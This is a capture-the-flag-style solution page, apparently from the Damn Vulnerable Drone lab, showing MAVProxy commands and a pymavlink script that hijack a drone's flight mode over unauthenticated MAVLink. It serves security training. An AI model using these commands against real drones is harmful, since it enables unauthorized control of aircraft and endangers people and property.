# Flight Mode Injection

**Category:** Injection

**Tagline:** *Changing the flight mode of the drone through a command injection.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Flight-Mode-Injection)

---

## Description

Changing the flight mode of a drone using MAVProxy involves sending commands to switch between modes such as Stabilize, Guided, Auto, Loiter, and others. This process is known as flight mode injection — where an attacker injects a mode change command into the MAVLink communication stream to override the current flight behavior without operator authorization.

---

## Resources

- [MAVProxy](https://github.com/ArduPilot/MAVProxy)

---

## Solution Guide

### Step 1. Install MAVProxy

```bash
sudo apt-get install python3-dev python3-opencv python3-wxgtk4.0 \
python3-pip python3-matplotlib python3-lxml python3-pygame

pip3 install PyYAML mavproxy --user
echo 'export PATH="$PATH:$HOME/.local/bin"' >> ~/.bashrc
```

### Step 2. Connect to the Drone

```bash
mavproxy.py --master=tcp:10.13.0.3:5760
```

### Step 3. Inject Flight Mode Change

Once connected, inject a flight mode change:

```bash
# Switch to GUIDED mode (attacker controls navigation)
mode GUIDED

# Switch to LOITER (drone hovers in place)
mode LOITER

# Switch to LAND (force immediate landing)
mode LAND

# Switch to RTL (Return To Launch)
mode RTL

# Switch to STABILIZE (minimal autopilot assistance)
mode STABILIZE
```

### Step 4. Python Automation

```python
from pymavlink import mavutil
import time

mav = mavutil.mavlink_connection('tcp:10.13.0.3:5760')
mav.wait_heartbeat()
print("Connected to drone")

# Set mode to GUIDED
mav.set_mode_apm('GUIDED')
time.sleep(1)

# Verify mode change
msg = mav.recv_match(type='HEARTBEAT', blocking=True, timeout=5)
print(f"Current mode: {mavutil.mode_string_v10(msg)}")
```

### Available Flight Modes (ArduCopter)

| Mode | Value | Description |
|------|-------|-------------|
| STABILIZE | 0 | Manual, stabilization assist |
| GUIDED | 4 | Attacker controls position |
| AUTO | 3 | Follows uploaded mission |
| LOITER | 5 | Hold position |
| LAND | 9 | Immediate landing |
| RTL | 6 | Return to launch point |
